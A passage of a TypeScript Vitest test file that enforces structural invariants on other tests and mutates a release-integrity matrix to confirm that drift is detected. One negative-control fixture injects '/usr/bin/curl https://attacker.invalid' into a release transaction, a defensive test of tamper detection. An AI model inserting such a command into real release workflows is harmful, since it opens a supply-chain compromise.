/** Recognize an unconditional Vitest-style skip statement before an assertion. */
function isCallbackSkipStatement(statement: ts.Statement, bindings: CallbackSkipBindings): boolean {
  if (!ts.isExpressionStatement(statement)) return false;
  let expression = statement.expression;
  while (
    ts.isParenthesizedExpression(expression) ||
    ts.isAwaitExpression(expression) ||
    ts.isVoidExpression(expression)
  ) {
    expression = expression.expression;
  }
  return isCallbackSkipCall(expression, bindings);
}

/** Recognize only obvious unconditional exits; this is not intended to be a full CFG. */
function statementObviouslyTerminates(
  statement: ts.Statement,
  extraTerminator?: (candidate: ts.Statement) => boolean
): boolean {
  if (ts.isReturnStatement(statement) || ts.isThrowStatement(statement) || extraTerminator?.(statement) === true)
    return true;
  if (ts.isBlock(statement)) {
    return statement.statements.some((nested) => statementObviouslyTerminates(nested, extraTerminator));
  }
  if (ts.isIfStatement(statement)) {
    if (isLiteralBoolean(statement.expression, true)) {
      return statementObviouslyTerminates(statement.thenStatement, extraTerminator);
    }
    if (isLiteralBoolean(statement.expression, false)) {
      return (
        statement.elseStatement !== undefined && statementObviouslyTerminates(statement.elseStatement, extraTerminator)
      );
    }
    return (
      statement.elseStatement !== undefined &&
      statementObviouslyTerminates(statement.thenStatement, extraTerminator) &&
      statementObviouslyTerminates(statement.elseStatement, extraTerminator)
    );
  }
  return false;
}

/** Find assertions reachable under the small, explicit guards above. */
function nodeHasReachableAssertion(node: ts.Node, skipBindings?: CallbackSkipBindings): boolean {
  if (isAssertionCall(node)) return true;
  if (ts.isFunctionLike(node)) return false;
  if (ts.isBlock(node)) {
    for (const statement of node.statements) {
      if (nodeHasReachableAssertion(statement, skipBindings)) return true;
      if (
        statementObviouslyTerminates(
          statement,
          skipBindings === undefined ? undefined : (candidate) => isCallbackSkipStatement(candidate, skipBindings)
        )
      ) {
        break;
      }
    }
    return false;
  }
  if (ts.isIfStatement(node)) {
    if (nodeHasReachableAssertion(node.expression, skipBindings)) return true;
    if (isLiteralBoolean(node.expression, false)) {
      return node.elseStatement !== undefined && nodeHasReachableAssertion(node.elseStatement, skipBindings);
    }
    if (isLiteralBoolean(node.expression, true)) return nodeHasReachableAssertion(node.thenStatement, skipBindings);
    return (
      nodeHasReachableAssertion(node.thenStatement, skipBindings) ||
      (node.elseStatement !== undefined && nodeHasReachableAssertion(node.elseStatement, skipBindings))
    );
  }
  if (ts.isBinaryExpression(node)) {
    if (nodeHasReachableAssertion(node.left, skipBindings)) return true;
    if (node.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandToken && isLiteralBoolean(node.left, false)) {
      return false;
    }
    if (node.operatorToken.kind === ts.SyntaxKind.BarBarToken && isLiteralBoolean(node.left, true)) return false;
    return nodeHasReachableAssertion(node.right, skipBindings);
  }
  if (ts.isConditionalExpression(node)) {
    if (nodeHasReachableAssertion(node.condition, skipBindings)) return true;
    if (isLiteralBoolean(node.condition, true)) return nodeHasReachableAssertion(node.whenTrue, skipBindings);
    if (isLiteralBoolean(node.condition, false)) return nodeHasReachableAssertion(node.whenFalse, skipBindings);
    return (
      nodeHasReachableAssertion(node.whenTrue, skipBindings) || nodeHasReachableAssertion(node.whenFalse, skipBindings)
    );
  }
  if (ts.isWhileStatement(node) && isLiteralBoolean(node.expression, false)) {
    return nodeHasReachableAssertion(node.expression, skipBindings);
  }
  if (ts.isForStatement(node) && node.condition !== undefined && isLiteralBoolean(node.condition, false)) {
    return (
      (node.initializer !== undefined && nodeHasReachableAssertion(node.initializer, skipBindings)) ||
      nodeHasReachableAssertion(node.condition, skipBindings)
    );
  }

  let found = false;
  ts.forEachChild(node, (child) => {
    if (!found && nodeHasReachableAssertion(child, skipBindings)) found = true;
  });
  return found;
}

/** Inspect one test callback without borrowing assertions from nested functions. */
function testCallbackHasAssertion(callback: ts.ArrowFunction | ts.FunctionExpression): boolean {
  return nodeHasReachableAssertion(callback.body, callbackSkipBindings(callback));
}

type RegistrationName = "it" | "test" | "describe";

/** Return a supported direct registration name; wrappers such as `it.each` fail closed. */
function registrationName(call: ts.CallExpression): RegistrationName | null {
  if (!ts.isIdentifier(call.expression)) return null;
  const name = call.expression.text;
  return name === "it" || name === "test" || name === "describe" ? name : null;
}

/** True only for the obvious Vitest options bypass `{ skip: true }`. */
function hasLiteralSkipTrue(node: ts.Expression): boolean {
  if (!ts.isObjectLiteralExpression(node)) return false;
  return node.properties.some((property) => {
    if (!ts.isPropertyAssignment(property)) return false;
    const name = property.name;
    const isSkip =
      ((ts.isIdentifier(name) || ts.isStringLiteralLike(name)) && name.text === "skip") ||
      (ts.isComputedPropertyName(name) && ts.isStringLiteralLike(name.expression) && name.expression.text === "skip");
    return isSkip && isLiteralBoolean(property.initializer, true);
  });
}

/** Find a registration callback unless an earlier options object explicitly skips it. */
function registrationCallback(call: ts.CallExpression): ts.ArrowFunction | ts.FunctionExpression | undefined {
  for (let index = 1; index < call.arguments.length; index++) {
    const argument = call.arguments[index];
    if (argument === undefined) continue;
    if (ts.isArrowFunction(argument) || ts.isFunctionExpression(argument)) {
      if (call.arguments.slice(1, index).some((option) => hasLiteralSkipTrue(option))) return undefined;
      return argument;
    }
  }
  return undefined;
}

/** Return supported registrations from a direct statement list. */
function registrationsInStatements(statements: readonly ts.Statement[]): ts.CallExpression[] {
  const registrations: ts.CallExpression[] = [];
  for (const statement of statements) {
    if (
      ts.isExpressionStatement(statement) &&
      ts.isCallExpression(statement.expression) &&
      registrationName(statement.expression) !== null
    ) {
      registrations.push(statement.expression);
    }
    if (statementObviouslyTerminates(statement)) break;
  }
  return registrations;
}

/** Return registrations that are direct statements in one source/describe body. */
function directRegistrations(body: ts.SourceFile | ts.ArrowFunction | ts.FunctionExpression): ts.CallExpression[] {
  if (ts.isSourceFile(body)) return registrationsInStatements(body.statements);
  if (ts.isBlock(body.body)) return registrationsInStatements(body.body.statements);
  if (ts.isCallExpression(body.body) && registrationName(body.body) !== null) {
    return [body.body];
  }
  return [];
}

type FocusTimeoutVitestBinding = "beforeAll" | "describe" | "it";

const FOCUS_TIMEOUT_FILENAME = "tests/no-internal-imports.test.ts";
const FOCUS_TIMEOUT_SUITE_TITLE = "Class A invariant — no test imports value from registration boilerplate";
const FOCUS_TIMEOUT_SUITE_PROBLEM = `${FOCUS_TIMEOUT_FILENAME} must retain one direct top-level suite ${FOCUS_TIMEOUT_SUITE_TITLE}`;
const FOCUS_TIMEOUT_REGISTRATION_PROBLEM = `${FOCUS_TIMEOUT_FILENAME} must retain one first direct beforeAll hook with exact timeout 45_000`;
const FOCUS_TIMEOUT_TEST_REGISTRATIONS = [
  {
    lowerTimeout: "59_999",
    raisedTimeout: "60_001",
    timeout: "60_000",
    title: "keeps test imports and the exact coverage-only isolation boundary closed"
  },
  {
    lowerTimeout: "89_999",
    raisedTimeout: "90_001",
    timeout: "90_000",
    title: "NEGATIVE control: restricted imports and coverage isolation drift are rejected"
  }
] as const;

function focusTimeoutTestProblem(registration: (typeof FOCUS_TIMEOUT_TEST_REGISTRATIONS)[number]): string {
  return (
    `${FOCUS_TIMEOUT_FILENAME} must retain one direct async it registration with exact timeout ` +
    `${registration.timeout}: ${registration.title}`
  );
}

/** Require the exact Vitest bindings that give the timeout registration authority. */
function focusTimeoutVitestBindingProblems(sourceFile: ts.SourceFile): string[] {
  const requiredBindings: readonly FocusTimeoutVitestBinding[] = ["beforeAll", "describe", "it"];
  const directCounts = new Map<FocusTimeoutVitestBinding, number>();
  const competingCounts = new Map<FocusTimeoutVitestBinding, number>();
  for (const binding of requiredBindings) {
    directCounts.set(binding, 0);
    competingCounts.set(binding, 0);
  }

  const recordCompetingBinding = (name: ts.BindingName): void => {
    if (ts.isIdentifier(name)) {
      const binding = requiredBindings.find((candidate) => candidate === name.text);
      if (binding !== undefined) {
        competingCounts.set(binding, (competingCounts.get(binding) ?? 0) + 1);
      }
      return;
    }
    for (const element of name.elements) {
      if (ts.isBindingElement(element)) recordCompetingBinding(element.name);
    }
  };

  const visitRuntimeBindings = (node: ts.Node): void => {
    if (ts.isImportDeclaration(node)) {
      const clause = node.importClause;
      if (clause === undefined || clause.isTypeOnly) return;
      if (clause.name !== undefined) recordCompetingBinding(clause.name);
      const bindings = clause.namedBindings;
      if (bindings === undefined) return;
      if (ts.isNamespaceImport(bindings)) {
        recordCompetingBinding(bindings.name);
        return;
      }
      const isVitestImport = ts.isStringLiteral(node.moduleSpecifier) && node.moduleSpecifier.text === "vitest";
      for (const element of bindings.elements) {
        if (element.isTypeOnly) continue;
        const binding = requiredBindings.find((candidate) => candidate === element.name.text);
        if (isVitestImport && element.propertyName === undefined && binding !== undefined) {
          directCounts.set(binding, (directCounts.get(binding) ?? 0) + 1);
        } else {
          recordCompetingBinding(element.name);
        }
      }
      return;
    }
    if (ts.isImportEqualsDeclaration(node)) {
      if (!node.isTypeOnly) recordCompetingBinding(node.name);
      return;
    }
    if (ts.isVariableDeclaration(node) || ts.isParameter(node)) {
      recordCompetingBinding(node.name);
    } else if (
      ts.isFunctionDeclaration(node) ||
      ts.isFunctionExpression(node) ||
      ts.isClassDeclaration(node) ||
      ts.isClassExpression(node) ||
      ts.isEnumDeclaration(node)
    ) {
      if (node.name !== undefined) recordCompetingBinding(node.name);
    } else if (ts.isModuleDeclaration(node) && ts.isIdentifier(node.name)) {
      recordCompetingBinding(node.name);
    }
    ts.forEachChild(node, visitRuntimeBindings);
  };
  visitRuntimeBindings(sourceFile);

  return requiredBindings.flatMap((binding) => {
    const direct = directCounts.get(binding) ?? 0;
    const competing = competingCounts.get(binding) ?? 0;
    return direct === 1 && competing === 0
      ? []
      : [
          `${FOCUS_TIMEOUT_FILENAME} must bind ${binding} through one direct unaliased runtime vitest named import ` +
            `and no competing runtime bindings; found direct ${direct}, competing ${competing}`
        ];
  });
}

/** Independently pin the reachable bounded focus-census and OIA-wiring hook. */
function focusTimeoutRegistrationProblems(source: string): string[] {
  const sourceFile = ts.createSourceFile(
    FOCUS_TIMEOUT_FILENAME,
    source,
    ts.ScriptTarget.Latest,
    true,
    ts.ScriptKind.TS
  );
  const internalSourceFile = sourceFile as ts.SourceFile & {
    readonly parseDiagnostics?: readonly ts.Diagnostic[];
  };
  const parseDiagnostic = internalSourceFile.parseDiagnostics?.[0];
  if (parseDiagnostic !== undefined) {
    return [`${FOCUS_TIMEOUT_FILENAME} must remain parseable (TS${parseDiagnostic.code})`];
  }

  const bindingProblems = focusTimeoutVitestBindingProblems(sourceFile);
  const suites = sourceFile.statements.flatMap((statement) => {
    if (!ts.isExpressionStatement(statement) || !ts.isCallExpression(statement.expression)) return [];
    const call = statement.expression;
    const title = call.arguments[0];
    if (
      !ts.isIdentifier(call.expression) ||
      call.expression.text !== "describe" ||
      title === undefined ||
      !ts.isStringLiteral(title) ||
      title.text !== FOCUS_TIMEOUT_SUITE_TITLE
    ) {
      return [];
    }
    return [call];
  });
  const suite = suites.length === 1 ? suites[0] : undefined;
  const suiteCallback = suite?.arguments[1];
  if (
    suite === undefined ||
    suite.questionDotToken !== undefined ||
    suite.typeArguments !== undefined ||
    suite.arguments.length !== 2 ||
    suiteCallback === undefined ||
    !ts.isArrowFunction(suiteCallback) ||
    suiteCallback.modifiers?.some((modifier) => modifier.kind === ts.SyntaxKind.AsyncKeyword) === true ||
    suiteCallback.typeParameters !== undefined ||
    suiteCallback.parameters.length !== 0 ||
    !ts.isBlock(suiteCallback.body)
  ) {
    return [...bindingProblems, FOCUS_TIMEOUT_SUITE_PROBLEM];
  }

  const registrations = suiteCallback.body.statements.flatMap((statement, statementIndex) => {
    if (!ts.isExpressionStatement(statement) || !ts.isCallExpression(statement.expression)) return [];
    const call = statement.expression;
    if (!ts.isIdentifier(call.expression) || call.expression.text !== "beforeAll") return [];
    return [{ call, statementIndex }];
  });
  const registrationEntry = registrations.length === 1 ? registrations[0] : undefined;
  const registration = registrationEntry?.call;
  const callback = registration?.arguments[0];
  const timeout = registration?.arguments[1];
  const callbackModifiers = callback !== undefined && ts.isArrowFunction(callback) ? callback.modifiers : undefined;
  const registrationIsExact =
    registration !== undefined &&
    registrationEntry?.statementIndex === 0 &&
    registration.questionDotToken === undefined &&
    registration.typeArguments === undefined &&
    registration.arguments.length === 2 &&
    callback !== undefined &&
    ts.isArrowFunction(callback) &&
    callbackModifiers?.length === 1 &&
    callbackModifiers[0]?.kind === ts.SyntaxKind.AsyncKeyword &&
    callback.typeParameters === undefined &&
    callback.parameters.length === 0 &&
    ts.isBlock(callback.body) &&
    timeout !== undefined &&
    ts.isNumericLiteral(timeout) &&
    timeout.getText(sourceFile) === "45_000";
  const testRegistrationProblems = FOCUS_TIMEOUT_TEST_REGISTRATIONS.flatMap((expected, expectedIndex) => {
    const matches = suiteCallback.body.statements.flatMap((statement, statementIndex) => {
      if (!ts.isExpressionStatement(statement) || !ts.isCallExpression(statement.expression)) return [];
      const call = statement.expression;
      const title = call.arguments[0];
      return ts.isIdentifier(call.expression) &&
        call.expression.text === "it" &&
        title !== undefined &&
        ts.isStringLiteral(title) &&
        title.text === expected.title
        ? [{ call, statementIndex }]
        : [];
    });
    const testRegistrationEntry = matches.length === 1 ? matches[0] : undefined;
    const testRegistration = testRegistrationEntry?.call;
    const testCallback = testRegistration?.arguments[1];
    const testTimeout = testRegistration?.arguments[2];
    const testCallbackModifiers =
      testCallback !== undefined && ts.isArrowFunction(testCallback) ? testCallback.modifiers : undefined;
    const testRegistrationIsExact =
      testRegistration !== undefined &&
      testRegistrationEntry?.statementIndex === expectedIndex + 1 &&
      testRegistration.questionDotToken === undefined &&
      testRegistration.typeArguments === undefined &&
      testRegistration.arguments.length === 3 &&
      testCallback !== undefined &&
      ts.isArrowFunction(testCallback) &&
      testCallbackModifiers?.length === 1 &&
      testCallbackModifiers[0]?.kind === ts.SyntaxKind.AsyncKeyword &&
      testCallback.typeParameters === undefined &&
      testCallback.parameters.length === 0 &&
      ts.isBlock(testCallback.body) &&
      testTimeout !== undefined &&
      ts.isNumericLiteral(testTimeout) &&
      testTimeout.getText(sourceFile) === expected.timeout;
    return testRegistrationIsExact ? [] : [focusTimeoutTestProblem(expected)];
  });
  return [
    ...bindingProblems,
    ...(registrationIsExact ? [] : [FOCUS_TIMEOUT_REGISTRATION_PROBLEM]),
    ...testRegistrationProblems
  ];
}

/** A negative `describe` owns assertions only through direct nested registrations. */
function describeCallbackHasAssertion(callback: ts.ArrowFunction | ts.FunctionExpression): boolean {
  return directRegistrations(callback).some((call) => {
    const name = registrationName(call);
    const nestedCallback = registrationCallback(call);
    if (name === null || nestedCallback === undefined) return false;
    return name === "describe"
      ? describeCallbackHasAssertion(nestedCallback)
      : testCallbackHasAssertion(nestedCallback);
  });
}

/** Match a standalone title token rather than a substring such as `NONNEGATIVE`. */
function hasNegativeControlTitle(title: string): boolean {
  for (const match of title.matchAll(/NEGATIVE|negative[-_]control/gu)) {
    const start = match.index;
    const matched = match[0];
    if (start === undefined || matched === undefined) continue;
    const before = [...title.slice(0, start)].at(-1);
    const after = [...title.slice(start + matched.length)][0];
    if (before !== undefined && /[\p{L}\p{N}_]/u.test(before)) continue;
    if (after !== undefined && /[\p{L}\p{N}_]/u.test(after)) continue;
    if (title.slice(0, start).toLowerCase().endsWith("non-")) continue;
    return true;
  }
  return false;
}

/** Search a direct registration tree for a literal-titled NEGATIVE control. */
function registrationTreeHasNegativeControl(call: ts.CallExpression): boolean {
  const name = registrationName(call);
  const callback = registrationCallback(call);
  if (name === null || callback === undefined) return false;

  const title = call.arguments[0];
  if (
    title !== undefined &&
    ts.isStringLiteralLike(title) &&
    hasNegativeControlTitle(title.text) &&
    (name === "describe" ? describeCallbackHasAssertion(callback) : testCallbackHasAssertion(callback))
  ) {
    return true;
  }
  return name === "describe" && directRegistrations(callback).some(registrationTreeHasNegativeControl);
}

/** Only registered top-level/direct-describe tests can provide coverage. */
function sourceHasNegativeControl(filename: string, content: string): boolean {
  const sourceFile = ts.createSourceFile(filename, content, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  return directRegistrations(sourceFile).some(registrationTreeHasNegativeControl);
}

/** Accept only a standalone, non-empty single-line exemption comment in lines 1–50. */
function hasHeaderExemption(filename: string, content: string): boolean {
  const sourceFile = ts.createSourceFile(filename, content, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  const lineStarts = sourceFile.getLineStarts();
  const scanner = ts.createScanner(ts.ScriptTarget.Latest, false, ts.LanguageVariant.Standard, content);
  for (let token = scanner.scan(); token !== ts.SyntaxKind.EndOfFileToken; token = scanner.scan()) {
    const tokenPosition = scanner.getTokenPos();
    const { line } = sourceFile.getLineAndCharacterOfPosition(tokenPosition);
    if (line >= 50) break;
    if (token !== ts.SyntaxKind.SingleLineCommentTrivia) continue;

    const lineStart = lineStarts[line] ?? 0;
    if (content.slice(lineStart, tokenPosition).trim() !== "") continue;
    if (/^\/\/\s*META-INVARIANT-EXEMPT:\s*\S.*$/.test(scanner.getTokenText())) return true;
  }
  return false;
}

/** Pure check: invariant file has NEGATIVE coverage OR a reviewed exemption. */
function checkInvariantHasNegativeCoverage(filename: string, content: string): string | null {
  // Path (a): an INLINE negative-control TEST — the token inside an
  // it()/test()/describe() title, whose CALLBACK BODY actually asserts. Repo
  // convention is mixed-case ("NEGATIVE" / "negative-control"); accept both.
  // Parse declarations structurally so a callback cannot be vacuous, borrow a
  // later assertion, or satisfy the rule with assertion-shaped inert text.
  if (sourceHasNegativeControl(filename, content)) return null;

  // Path (b): explicit reviewed exemption reason. Format:
  //   // META-INVARIANT-EXEMPT: <reason>
  // Must be a standalone single-line comment with a non-empty reason in the
  // first 50 lines. Strings, block comments, and empty markers do not count.
  if (hasHeaderExemption(filename, content)) return null;

  return (
    `${filename} has no INLINE NEGATIVE control test and no META-INVARIANT-EXEMPT marker. ` +
    `Add either: (a) a negative-control test whose it()/test()/describe() TITLE contains "NEGATIVE" ` +
    `(a test that drives the invariant logic with intentionally-drifted input and asserts the ` +
    `violation IS detected), OR (b) a "// META-INVARIANT-EXEMPT: <reason>" comment in the first ` +
    `50 lines stating the reviewed reason (a bare comment mentioning ` +
    `"negative" no longer counts — see the rc.21 audit).`
  );
}

describe("META-invariant: exact structural census + NEGATIVE control coverage", () => {
  // PR #443 raised hybrid candidate-audit invocations from 24 to 53; the m109-m110
  // migration adds 12 bounded candidates for 65 total, and m111, paired m112-m113, m114-m164,
  // plus the nested m108->m107, m140->m139, and m145->m144 dependency pairs reuse those exact
  // candidate slots without adding another full matrix scan. The current v3 workload is
  // CPU-bound and the exact Node 22 floor proved the old 480s ceiling insufficient under
  // full-suite contention (481.474s after a 327.383s run of the same source). Keep a finite
  // 720s local breaker inside the 20-minute full-suite jobs without dropping work.
  beforeAll(async () => {
    const [matrixSource, fixtureBefore, transitionAuthority] = await Promise.all([
      fs.readFile(releaseIntegritySourcePath, "utf8"),
      fs.readFile(releaseMutationIdentityFixturePath, "utf8"),
      fs.readFile(releaseMutationTransitionFixturePath, "utf8")
    ]);
    expect(sha256Text(fixtureBefore)).toBe(RELEASE_MUTATION_IDENTITY_FIXTURE_SHA256);
    expect(sha256Text(transitionAuthority)).toBe(RELEASE_MUTATION_TRANSITION_FIXTURE_SHA256);

    // The immutable fixture remains historical authority after the current source deliberately
    // adopts a mixed legacy/declarative representation; it is never regenerated or rewritten here.
    expect(await fs.readFile(releaseMutationIdentityFixturePath, "utf8")).toBe(fixtureBefore);
    const outsideSliceCommentDrift = replaceExactly(
      matrixSource,
      "// @ts-expect-error — .mjs consumer helpers have no declaration file; the release invariant exercises cleanup behavior.",
      "// @ts-expect-error — .mjs consumer helpers have no declaration file; the release invariant exercises cleanup contract."
    );
    // The current positive control must cross the versioned v2->v3 authority. The legacy auditor
    // below remains intentionally historical and is used only to retain its detailed mutation
    // negative controls; it is no longer allowed to define whether the current baseline is clean.
    expect(releaseMutationVersionedTransitionAuditProblems(matrixSource, fixtureBefore, transitionAuthority)).toEqual(
      []
    );
    expect(
      releaseMutationVersionedTransitionAuditProblems(outsideSliceCommentDrift, fixtureBefore, transitionAuthority)
    ).toEqual(expect.arrayContaining([expect.stringMatching(/current matrix source witness mismatch/)]));
    const preparedAudit = createReleaseMutationIdentityAuditor(fixtureBefore);
    const historicalBaselineProblems = preparedAudit.auditMatrix(matrixSource);
    const historicalMutationProblems = (candidate: string): string[] =>
      diagnosticMultisetDifference(preparedAudit.auditMatrix(candidate), historicalBaselineProblems);
    const historicalFixtureMutationProblems = (candidateFixture: string): string[] =>
      diagnosticMultisetDifference(
        releaseMutationIdentityAuditProblems(matrixSource, candidateFixture),
        historicalBaselineProblems
      );
    const crossGenerationMutationProblems = (candidate: string): string[] => [
      ...historicalMutationProblems(candidate),
      ...releaseMutationVersionedTransitionAuditProblems(candidate, fixtureBefore, transitionAuthority)
    ];
    const versionedProblemsWithCoarseWitnessesRepinned = (candidate: string): string[] => {
      const observation = observeReleaseMutationTransitionMatrix(candidate);
      if (observation.matrixSliceSha256 === null) throw new Error("causal control lost the current matrix slice");
      const repinnedAuthority = JSON.parse(transitionAuthority) as {
        current: { matrixSliceSha256: string; matrixSourceSha256: string };
      };
      repinnedAuthority.current.matrixSourceSha256 = observation.sourceSha256;
      repinnedAuthority.current.matrixSliceSha256 = observation.matrixSliceSha256;
      return releaseMutationVersionedTransitionAuditProblems(
        candidate,
        fixtureBefore,
        JSON.stringify(repinnedAuthority)
      );
    };
    expect(crossGenerationMutationProblems(matrixSource)).toEqual([]);
    // Subtract the historical auditor's known current-transition debt as a multiset. Its detailed
    // mutation diagnostics remain useful, but pre-existing v2-vs-v3 findings cannot satisfy a
    // candidate's negative control or mask a missing candidate-specific diagnostic.
    const firstRepeatedProblems = historicalMutationProblems(outsideSliceCommentDrift);
    const stableRepeatedProblems = [...firstRepeatedProblems];
    expect(firstRepeatedProblems).toEqual([
      expect.stringMatching(/release mutation hybrid current source must retain exact SHA-256/)
    ]);

    // NEGATIVE control: a singleton primary matcher must remain an unconditional direct
    // callback statement. Wrapping the exact matcher in a branch preserves its bytes but
    // destroys the causal guarantee that the mutation is actually asserted. The v4 PR A
    // matrix retired the npm case-folded env case, so this control targets a live
    // singleton owner instead of the historical release.case.m001 matcher.
    const singletonPollingMatcher = [
      '    expect(releasePollProblems(replaceExactly(workflow, "timeout-minutes: 240", "timeout-minutes: 239"))).toContain(',
      '      "release polling must outlive the blocking package-consumer matrix and leave publication headroom"',
      "    );"
    ].join("\n");
    const conditionalSingletonMatcher = replaceExactly(
      matrixSource,
      singletonPollingMatcher,
      `    if (false) {\n${singletonPollingMatcher}\n    }`
    );
    const conditionalSingletonProblems = versionedProblemsWithCoarseWitnessesRepinned(conditionalSingletonMatcher);
    expect(conditionalSingletonProblems).not.toEqual(
      expect.arrayContaining([expect.stringMatching(/current matrix (?:source|slice) witness mismatch/)])
    );
    expect(conditionalSingletonProblems).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /release mutation hybrid singleton primary matcher .*release\.case\.m192.*unconditional direct execution/
        )
      ])
    );

    const mcpbSpreadOverride = replaceExactly(
      matrixSource,
      [
        '      integrity: readFileSync(new URL("../scripts/check-release-integrity.mjs", import.meta.url), "utf8"),',
        '      npmArtifact: readFileSync(new URL("../scripts/npm-package-artifact.mjs", import.meta.url), "utf8"),',
        '      packageLock: readFileSync(new URL("../package-lock.json", import.meta.url), "utf8"),'
      ].join("\n"),
      [
        '      integrity: readFileSync(new URL("../scripts/check-release-integrity.mjs", import.meta.url), "utf8"),',
        '      ...[{ integrity: "alternate release integrity source" }][0],',
        '      npmArtifact: readFileSync(new URL("../scripts/npm-package-artifact.mjs", import.meta.url), "utf8"),',
        '      packageLock: readFileSync(new URL("../package-lock.json", import.meta.url), "utf8"),'
      ].join("\n")
    );
    expect(historicalMutationProblems(mcpbSpreadOverride)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation hybrid current source must retain exact SHA-256/),
        expect.stringMatching(/release mutation hybrid current matrix slice must retain exact SHA-256/),
        expect.stringMatching(
          /release mutation hybrid mcpbInputs must be one exact frozen source object with 14 direct reviewed properties/
        )
      ])
    );

    const sameHashRemainingFixture = replaceExactly(
      fixtureBefore,
      "6339e5c510913eafb1defe67939b667f2d19461df01fe4e791b3ee7afb2a8909",
      "2523c1c577061ab48258e780f02ccda0cba9ca0ac209d9cf3362a2e7680fc9b1"
    );
    const sameHashRemainingProblems = historicalFixtureMutationProblems(sameHashRemainingFixture);
    expect(sameHashRemainingProblems).toContainEqual(
      expect.stringMatching(/release mutation identity fixture must remain byte-exact SHA-256/)
    );
    expect(
      sameHashRemainingProblems.filter((problem) =>
        problem.includes("release mutation hybrid frozen ID release.m002 must exist in exactly one legacy XOR")
      )
    ).toEqual([]);

    const splitReleaseLoop = [
      "    for (const splitReleaseMutant of splitReleaseMutants) {",
      "      expect(mcpbContractProblems({ ...mcpbInputs, release: splitReleaseMutant })).toContain(",
      "        MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM",
      "      );",
      "    }"
    ].join("\n");
    const taintedReleaseTransactionCase = [
      [
        "    const taintedTransaction = `",
        "$",
        "{mcpbInputs.releaseTransaction.slice(0, -1)}\\n/usr/bin/curl https://attacker.invalid\\n`;"
      ].join(""),
      '    const taintedTransactionHash = createHash("sha256").update(taintedTransaction).digest("hex");',
      "    expect(",
      "      mcpbContractProblems({",
      "        ...mcpbInputs,",
      "        release: replaceExactly(",
      "          mcpbInputs.release,",
      "          SPLIT_CONTRACT_SHA256.githubTransactionSource,",
      "          taintedTransactionHash",
      "        ),",
      "        releaseTransaction: taintedTransaction",
      "      })",
      "    ).toContain(MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM);"
    ].join("\n");

    // NEGATIVE control: a runtime transform between the exact array and shared loop
    // must fail the closed iterable topology even though every root call and matcher is unchanged.
    const reversedCurrentSplitIterable = replaceExactly(
      matrixSource,
      splitReleaseLoop,
      ["    splitReleaseMutants.reverse();", splitReleaseLoop].join("\n")
    );
    const reversedCurrentSplitProblems = versionedProblemsWithCoarseWitnessesRepinned(reversedCurrentSplitIterable);
    expect(reversedCurrentSplitProblems).not.toEqual(
      expect.arrayContaining([expect.stringMatching(/current matrix (?:source|slice) witness mismatch/)])
    );
    expect(reversedCurrentSplitProblems).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /release mutation transition shared primary matcher .*exact closed iterable\/runtime topology for 24 current root/
        )
      ])
    );

    // NEGATIVE control: current-only cases have frozen runtime order too. Moving the
    // shared m582-m626 family across m627 must fail after only coarse SHA witnesses are repinned.
    const reorderedCurrentSplitCases = replaceExactly(
      matrixSource,
      `${splitReleaseLoop}\n${taintedReleaseTransactionCase}`,
      `${taintedReleaseTransactionCase}\n${splitReleaseLoop}`
    );
    const reorderedCurrentSplitProblems = versionedProblemsWithCoarseWitnessesRepinned(reorderedCurrentSplitCases);
    expect(reorderedCurrentSplitProblems).not.toEqual(
      expect.arrayContaining([expect.stringMatching(/current matrix (?:source|slice) witness mismatch/)])
    );
    expect(reorderedCurrentSplitProblems).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /global case execution order must equal exact frozen primary-oracle order; .*expected release\.case\.m582.*found release\.case\.m627/
        )
      ])
    );

    // NEGATIVE control: a callback return can make every later matcher unreachable
    // without changing its AST bytes, so the current transition observer must reject it directly.
    const earlyCurrentMatrixReturn = replaceExactly(
      matrixSource,
      "    const splitReleaseMutants = [",
      "    if (true) return;\n    const splitReleaseMutants = ["
    );
    const earlyCurrentMatrixReturnProblems = versionedProblemsWithCoarseWitnessesRepinned(earlyCurrentMatrixReturn);
    expect(earlyCurrentMatrixReturnProblems).not.toEqual(
      expect.arrayContaining([expect.stringMatching(/current matrix (?:source|slice) witness mismatch/)])
    );
    expect(earlyCurrentMatrixReturnProblems).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/matrix callback must not return before all case executions; found return at/)
      ])
    );

    // NEGATIVE control: the indexed shared loop must consume its entire exact
    // dense case array, not a shortened literal prefix.
    const shortenedTransactionMutationLoop = replaceExactly(
      matrixSource,
      [
        "    for (let mutationIndex = 0; mutationIndex < 69; mutationIndex++) {",
        "      const { mutant, expectedProblem } = releaseTransactionMutationCases[mutationIndex]!;"
      ].join("\n"),
      [
        "    for (let mutationIndex = 0; mutationIndex < 68; mutationIndex++) {",
        "      const { mutant, expectedProblem } = releaseTransactionMutationCases[mutationIndex]!;"
      ].join("\n")
    );
    expect(crossGenerationMutationProblems(shortenedTransactionMutationLoop)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation hybrid current source must retain exact SHA-256/),
        expect.stringMatching(/release mutation hybrid current matrix slice must retain exact SHA-256/),
        expect.stringMatching(
          /release mutation hybrid shared primary matcher df5a0075.*exact closed iterable\/runtime topology for 69 frozen root/
        )
      ])
    );

    // NEGATIVE control: object aliases can retain both field names and matcher
    // text while routing the detector to expectedProblem instead of the mutant.
    const swappedTransactionBindings = replaceExactly(
      matrixSource,
      "      const { mutant, expectedProblem } = releaseTransactionMutationCases[mutationIndex]!;",
      "      const { mutant: expectedProblem, expectedProblem: mutant } = " +
        "releaseTransactionMutationCases[mutationIndex]!;"
    );
    expect(crossGenerationMutationProblems(swappedTransactionBindings)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation hybrid current source must retain exact SHA-256/),
        expect.stringMatching(/release mutation hybrid current matrix slice must retain exact SHA-256/),
        expect.stringMatching(
          /release mutation hybrid shared primary matcher df5a0075.*exact closed iterable\/runtime topology for 69 frozen root/
        )
      ])
    );

    // NEGATIVE control: tuple binding order is part of execution identity. The
    // same matcher text must not consume the diagnostic label as release source.
    const swappedTagIdentityBindings = replaceExactly(
      matrixSource,
      "    for (const [label, weakenedRelease] of [",
      "    for (const [weakenedRelease, label] of ["
    );
